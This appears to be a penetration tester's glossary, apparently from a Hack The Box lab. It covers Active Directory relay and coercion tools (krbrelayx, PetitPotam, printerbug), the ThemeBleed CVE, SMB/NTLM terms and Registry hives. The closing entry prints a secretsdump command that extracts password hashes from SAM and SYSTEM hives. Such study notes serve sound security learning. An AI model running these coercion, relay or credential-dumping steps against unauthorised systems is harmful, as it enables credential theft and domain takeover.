dnstool.py - dnstool.py is a Python-based tool designed to interact with Active Directory Integrated DNS (ADIDNS) through LDAP. It allows users to enumerate DNS zones and query, add, modify, remove, or delete DNS records stored in Active Directory. During penetration testing, dnstool.py is particularly useful for exploiting misconfigured DNS permissions, allowing an attacker with sufficient privileges to manipulate DNS records, such as creating an A record that associates an attacker-controlled hostname with an attacker-controlled IP address. This can be useful in attacks involving DNS manipulation, traffic redirection, and Kerberos relay scenarios. - https://github.com/dirkjanm/krbrelayx/blob/master/dnstool.py DELEGATE_HTB

printerbug.py - printerbug.py is a Python-based tool designed to trigger authentication coercion through the Windows Print Spooler service using RPC (Remote Procedure Call). It exploits the RpcRemoteFindFirstPrinterChangeNotificationEx functionality to make a remote machine initiate an outbound authentication connection to an attacker-controlled host. During penetration testing, printerbug.py is particularly useful for coercing machine accounts into authenticating to an attacker-controlled SMB server, potentially enabling attacks such as Kerberos or NTLM relay, depending on the authentication protocol, target configuration, and available protections. - https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py - https://dirkjanm.io/krbrelayx-unconstrained-delegation-abuse-toolkit/

krbrelayx.py - krbrelayx.py is a Python-based Kerberos relay and unconstrained delegation abuse tool designed to exploit Kerberos authentication mechanisms in Active Directory environments. It can operate in Kerberos relay mode, forwarding incoming Kerberos authentication attempts to specified target services, or in unconstrained delegation abuse mode, where it captures and decrypts incoming Ticket Granting Tickets (TGTs) using the credentials or keys of an account configured for unconstrained delegation. It also supports attacks against LDAP and Active Directory Certificate Services (AD CS), including ACL manipulation, computer account creation, delegation configuration, and certificate enrollment. During penetration testing, krbrelayx.py is particularly useful for exploiting unconstrained delegation, relaying Kerberos authentication, and abusing misconfigured AD permissions to escalate privileges or impersonate domain accounts. - https://github.com/dirkjanm/krbrelayx/blob/master/krbrelayx.py - https://dirkjanm.io/krbrelayx-unconstrained-delegation-abuse-toolkit/ - https://dirkjanm.io/relaying-kerberos-over-dns-with-krbrelayx-and-mitm6/

PetitPotam.py - PetitPotam.py is a Python-based proof-of-concept tool developed by Gilles Lionel (topotam), designed to coerce Windows machines into initiating outbound NTLM authentication attempts against an attacker-controlled host. It exploits functions within the Microsoft Encrypting File System Remote Protocol (MS-EFSRPC), particularly EfsRpcOpenFileRaw, through RPC named pipes such as \PIPE\lsarpc and \PIPE\efsrpc. By supplying a remote UNC path, the tool triggers the target machine to attempt to access that location, generating an authentication request using its machine account credentials. During penetration testing, PetitPotam is particularly useful for authentication coercion attacks, where the generated NTLM authentication can potentially be captured or relayed to services such as LDAP or Active Directory Certificate Services (AD CS), potentially enabling privilege escalation or domain compromise. Its effectiveness depends on the target's patch level, authentication configuration, and relay protections. - https://github.com/topotam/PetitPotam - https://github.com/ly4k/PetitPotam - https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-efsr/08796ba8-01c8-4872-9221-1000ec2eff31 - https://specterops.io/wp-content/uploads/sites/3/2025/04/SPO_NTLM_WhitePaper_Updated.pdf

.theme / .themepack - Windows theme file formats. A .theme file is an INI-based configuration file that defines desktop appearance settings, including colours, wallpapers, cursors, sounds and visual styles. Its [VisualStyles] section can reference an .msstyles file, which contains Windows visual style resources. A .themepack file is a CAB archive that packages a .theme file together with associated resources, such as wallpapers and sounds, for distribution. These formats are relevant to CVE-2023-38146 (ThemeBleed), which exploits vulnerable Windows handling of .msstyles signature verification and DLL loading to achieve code execution. Microsoft – https://learn.microsoft.com/en-us/windows/win32/controls/themesfileformat-overview DEFION – https://defion.security/en/research-labs/getting-system-on-windows-in-style/ Rapid7 – https://www.rapid7.com/db/modules/exploit/windows/fileformat/theme_dll_hijack_cve_2023_38146/

CVE-2023-38146 (ThemeBleed) - A Windows vulnerability involving a Time-of-Check to Time-of-Use (TOCTOU) flaw in the handling of visual style files. Windows verifies the digital signature of a theme verification DLL but does not adequately ensure that the DLL loaded afterwards is the same file that was verified. An attacker can exploit this behaviour to make Windows load a malicious DLL, potentially resulting in arbitrary code execution. - Sources: NVD – CVE-2023-38146, DEFION – Getting SYSTEM on Windows in Style

TOCTOU (Time-of-Check to Time-of-Use) - A type of race condition in which a resource is checked for a particular property, such as its integrity or permissions, but is changed before the application uses it. This can cause an application to trust a resource that is different from the one originally verified. - Source: CWE-367 – Time-of-check Time-of-use (TOCTOU) Race Condition.

Digital Signature Verification - A security mechanism used to verify the authenticity and integrity of a digitally signed file. Windows checks the file's signature to determine whether it was signed by a trusted publisher and whether its contents have been modified. - Source: Microsoft – WinVerifyTrust function.

PE (Portable Executable) - The standard executable file format used by Windows for .exe, .dll and other executable files. It defines the structure Windows uses to load and execute programs and libraries. - Source: Microsoft – PE Format.
SMB log terminology
smb2TreeConnect - An SMB2 operation through which a client connects to a shared resource on the server. - Source: Microsoft – SMB2 TREE_CONNECT.

smb2QueryInfo - An SMB2 operation used by a client to request information about a file, directory or other SMB object, such as metadata. It does not necessarily mean the file contents were downloaded. - Source: Microsoft – SMB2 QUERY_INFO.

smb2Read - An SMB2 operation used by a client to read data from an opened file on the server. - Source: Microsoft – SMB2 READ.

smb2Close - An SMB2 operation used to close an opened file or directory handle. - Source: Microsoft – SMB2 CLOSE.

AUTHENTICATE_MESSAGE - An NTLM message sent by the client as part of the authentication process. It contains the authentication response used by the server to validate the client's credentials. - Source: Microsoft – NTLM AUTHENTICATE_MESSAGE.

SMB Share - A network-accessible resource hosted by an SMB server. Clients connect to a share to access its files and folders. In the ThemeBleed PoC, the tb share exposes the files required for the exploitation process. - Source: Microsoft – Server Message Block Protocol.

IPC$ (Inter-Process Communication Share) - A special administrative SMB share used for inter-process communication and certain Windows network operations. It is commonly accessed during SMB connections and authentication. - Source: Microsoft – Server Message Block Protocol.

NTLMv2 - An authentication protocol used by Windows networks. During authentication, the client generates a challenge-response value using its credentials rather than sending its plaintext password over the network. The response can sometimes be captured and subjected to offline password-cracking attempts. - Source: Microsoft – MS-NLMP: NTLM Authentication Protocol.

SMB2 (Server Message Block 2) - The second major version of the SMB protocol, introduced to improve performance and efficiency over SMB1. It supports operations such as connecting to shares, opening files, reading data, retrieving file information and closing file handles. - Source: Microsoft – SMB2 Protocol Specification.


.ini (Initialization file) - A plain-text configuration file that stores settings used by applications and operating systems. It commonly uses an INI-style structure consisting of sections, key-value pairs and optional comments. Sections are enclosed in square brackets ([SectionName]), while settings are defined using key=value. INI files are commonly used on Windows to configure application behaviour without modifying the application's executable code. https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-getprivateprofilestring?utm_source=chatgpt.com https://en.wikipedia.org/wiki/INI_file?utm_source=chatgpt.com

Windows Registry - The Windows Registry is a hierarchical database used by the Windows operating system to store configuration information about the operating system, hardware, software, services and user accounts. It organizes information into root keys, subkeys and values. Windows and installed applications read and modify this information to determine how different components should behave. Unlike traditional configuration files, the Registry provides a centralized configuration database. https://learn.microsoft.com/en-us/windows/win32/sysinfo/structure-of-the-registry/ https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/windows-registry-advanced-users?utm_source=chatgpt.com

Reg - reg is a Windows command-line utility used to interact with the Windows Registry. It allows users to query, create, modify, delete, export, import and save Registry keys and values. Common subcommands include reg query, reg add, reg delete, reg export, reg import, reg save and reg load. It provides command-line access to Registry operations without requiring the graphical Registry Editor (regedit). https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/reg?utm_source=chatgpt.com https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/reg-save?utm_source=chatgpt.com

Registry Hive - A Registry Hive is a logical group of Registry keys, subkeys and values that has an associated set of supporting files. These files are loaded into memory when Windows starts or when a user logs in. Hives are stored in binary Registry file formats and contain structured configuration information. Examples include SAM, SYSTEM, SECURITY and SOFTWARE. The files are commonly located in C:\Windows\System32\config\. https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives?utm_source=chatgpt.com https://learn.microsoft.com/en-us/windows/win32/sysinfo/structure-of-the-registry/?utm_source=chatgpt.com

HKLM (HKEY_LOCAL_MACHINE) - HKLM is an abbreviation for HKEY_LOCAL_MACHINE, one of the predefined root keys of the Windows Registry. It contains system-wide configuration information that applies to the local computer rather than an individual user. Its subkeys include SAM, SYSTEM, SECURITY, SOFTWARE and HARDWARE. In penetration testing, HKLM is particularly relevant because it provides access to important system configuration and security-related Registry locations. https://learn.microsoft.com/en-us/windows/win32/sysinfo/structure-of-the-registry/?utm_source=chatgpt.com https://learn.microsoft.com/en-us/windows/win32/sysinfo/predefined-keys?utm_source=chatgpt.com

SAM (Security Account Manager) - SAM is a Windows Registry hive responsible for storing information about local user and group accounts. It contains account information, including usernames, Relative Identifiers (RIDs) and password hashes. Its corresponding physical hive file is normally located at C:\Windows\System32\config\SAM. In penetration testing, obtaining a copy of the SAM hive can allow an attacker to extract local account password hashes using tools such as Impacket's secretsdump.py. https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives?utm_source=chatgpt.com https://learn.microsoft.com/en-us/windows/win32/sysinfo/structure-of-the-registry?utm_source=chatgpt.com https://github.com/fortra/impacket?utm_source=chatgpt.com

SYSTEM (Registry Hive) - SYSTEM is a Windows Registry hive responsible for storing important operating system configuration information, including services, drivers, hardware and startup configuration. Its corresponding physical hive file is normally located at C:\Windows\System32\config\SYSTEM. It also contains boot key material used in the protection of local account password hashes stored in the SAM hive. During penetration testing, SYSTEM is commonly obtained alongside SAM to allow tools such as Impacket's secretsdump.py to recover local account hashes. https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives?utm_source=chatgpt.com https://github.com/fortra/impacket?utm_source=chatgpt.com

Registry Key - A Registry Key is a logical container within the Windows Registry that stores configuration information. Keys can contain additional subkeys and values, creating a hierarchical structure similar to directories and files in a filesystem. For example, HKLM\SYSTEM\CurrentControlSet\Services contains subkeys representing Windows services and their configurations. https://learn.microsoft.com/en-us/windows/win32/sysinfo/structure-of-the-registry/?utm_source=chatgpt.com

Registry Value - A Registry Value is an individual data entry stored inside a Registry Key. It contains a name, a data type and associated data. Common types include REG_SZ (string), REG_DWORD (32-bit integer), REG_QWORD (64-bit integer) and REG_BINARY (binary data). Values store the actual configuration information used by Windows and applications. - https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-value-types?utm_source=chatgpt.com https://learn.microsoft.com/en-us/windows/win32/sysinfo/structure-of-the-registry/?utm_source=chatgpt.com

Impacket secretsdump - secretsdump.py is an Impacket utility used to extract credentials and security secrets from Windows systems. It can process offline Registry hive files, including SAM and SYSTEM, to recover local account password hashes. It can also perform remote credential extraction when provided with appropriate authentication and access. impacket-secretsdump -sam sam -system system LOCAL https://github.com/fortra/impacket?utm_source=chatgpt.com https://github.com/fortra/impacket/blob/master/examples/secretsdump.py?utm_source=chatgpt.com
